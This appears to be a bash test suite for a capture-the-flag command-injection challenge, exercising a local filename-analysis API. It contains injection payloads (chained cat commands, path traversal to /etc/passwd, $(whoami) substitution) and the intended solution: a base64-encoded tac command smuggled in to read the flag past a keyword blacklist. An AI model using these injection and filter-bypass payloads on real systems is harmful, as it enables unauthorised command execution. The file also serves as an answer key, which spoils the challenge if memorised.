#!/bin/bash
# Test script for Command Archaeology CTF Challenge

set -e

echo "=================================="
echo "Command Archaeology - Test Suite"
echo "=================================="
echo ""

# Colors for output
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
NC='\033[0m' # No Color

URL="http://localhost:8087"
API_URL="${URL}/api/analyze"

# Function to test endpoint
test_endpoint() {
    local name="$1"
    local payload="$2"
    local expected="$3"
    local should_pass="$4"
    
    echo -n "Test: $name ... "
    
    response=$(curl -s -X POST "$API_URL" \
        -H "Content-Type: application/json" \
        -d "{\"filename\":\"$payload\"}" 2>&1)
    
    if echo "$response" | grep -q "$expected"; then
        if [ "$should_pass" = "true" ]; then
            echo -e "${GREEN}✓ PASS${NC}"
            return 0
        else
            echo -e "${RED}✗ FAIL (should be blocked)${NC}"
            return 1
        fi
    else
        if [ "$should_pass" = "true" ]; then
            echo -e "${RED}✗ FAIL${NC}"
            echo "  Expected: $expected"
            echo "  Got: $response"
            return 1
        else
            echo -e "${GREEN}✓ PASS (correctly blocked)${NC}"
            return 0
        fi
    fi
}

# Check if server is running
echo "Checking if server is accessible..."
if ! curl -s -f "$URL" > /dev/null 2>&1; then
    echo -e "${RED}✗ Server not accessible at $URL${NC}"
    echo "Please start the server with: docker-compose up"
    exit 1
fi
echo -e "${GREEN}✓ Server is running${NC}"
echo ""

# Test 1: Basic functionality
echo "=== Basic Functionality Tests ==="
test_endpoint "Valid filename" "sample.txt" "ASCII text" true
test_endpoint "Another valid file" "document.txt" "ASCII text" true
test_endpoint "Non-existent file" "nonexistent.txt" "cannot open" true
echo ""

# Test 2: Blacklist enforcement
echo "=== Blacklist Filter Tests ==="
test_endpoint "Direct cat command" "sample.txt; cat flag.txt" "Forbidden pattern" false
test_endpoint "Pipe operator" "sample.txt | cat secret" "Forbidden pattern" false
test_endpoint "AND operator" "sample.txt && ls" "Forbidden pattern" false
test_endpoint "OR operator" "sample.txt || whoami" "Forbidden pattern" false
test_endpoint "Keyword 'cat'" "sample_cat.txt" "Forbidden pattern" false
test_endpoint "Keyword 'flag'" "myflag.txt" "Forbidden pattern" false
test_endpoint "Path traversal" "../etc/passwd" "Forbidden pattern" false
echo ""

# Test 3: Command substitution (should work - for testing only)
echo "=== Command Substitution Tests ==="
test_endpoint "Basic whoami" "sample.txt \$(whoami)" "root\|app\|www-data" true
test_endpoint "PWD command" "sample.txt \$(pwd)" "/app/data" true
echo ""

# Test 4: Flag extraction (the actual exploit)
echo "=== Flag Extraction Tests ==="

# Generate base64 payloads
payload_tac=$(echo -n "tac /app/data/secret_flag.txt" | base64)
payload_nl=$(echo -n "nl /app/data/secret_flag.txt" | base64)
payload_strings=$(echo -n "strings /app/data/secret_flag.txt" | base64)

echo "Testing exploitation payloads..."
test_endpoint "Base64 + tac" "sample.txt \$(base64 -d<<<$payload_tac)" "42BCN{" true
test_endpoint "Base64 + nl" "sample.txt \$(base64 -d<<<$payload_nl)" "42BCN{" true
test_endpoint "Base64 + strings" "sample.txt \$(base64 -d<<<$payload_strings)" "42BCN{" true
echo ""

# Test 5: Hint system
echo "=== Hint System Tests ==="
for i in {1..5}; do
    echo -n "Hint $i ... "
    if curl -s "${URL}/api/hint?level=$i" | grep -q "hint"; then
        echo -e "${GREEN}✓ PASS${NC}"
    else
        echo -e "${RED}✗ FAIL${NC}"
    fi
done
echo ""

# Test 6: Error handling
echo "=== Error Handling Tests ==="
test_endpoint "Empty filename" "" "Invalid filename" false
test_endpoint "Too long filename" "$(printf 'a%.0s' {1..150})" "Invalid filename" false

echo -n "Missing filename parameter ... "
if curl -s -X POST "$API_URL" -H "Content-Type: application/json" -d '{}' | grep -q "Missing filename"; then
    echo -e "${GREEN}✓ PASS${NC}"
else
    echo -e "${RED}✗ FAIL${NC}"
fi
echo ""

# Summary
echo "=================================="
echo "Test suite completed!"
echo "=================================="
echo ""
echo "To manually test the exploit, use:"
echo "  Payload: sample.txt \$(base64 -d<<<$payload_tac)"
echo ""
echo "Or visit: $URL"
